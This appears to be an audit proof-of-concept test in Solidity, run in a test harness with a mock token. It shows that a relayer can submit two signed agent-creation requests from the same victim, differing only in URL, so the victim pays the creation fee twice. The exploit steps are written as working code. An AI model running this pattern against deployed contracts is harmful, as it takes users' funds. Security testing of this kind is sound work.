// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        address user = vm.addr(0xA11CE);
        address relayer = address(0xBEEF);

        _setup(user);

        _victim(user);
        _attacker(relayer);
        _protocol(blueprint.feeCollectionWalletAddress());

        bytes32 pid = keccak256("proj-l03");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://server1";
        string memory url2 = "https://server2";

        bytes memory sig1 = _sign(pid, proposal, url1);
        bytes memory sig2 = _sign(pid, proposal, url2);

        vm.prank(relayer);
        bytes32 req1 = blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url1, address(mockToken), sig1);

        vm.prank(relayer);
        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSelector(
                bytes4(keccak256("createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)")),
                pid, proposal, address(0), url2, address(mockToken), sig2
            )
        );
        assertTrue(ok2, "second signed fee-bearing request reverted/lost");

        assertTrue(req1 != bytes32(0), "first request missing");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 200e18, "both fees should be paid");
    }

    function _setup(address user) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
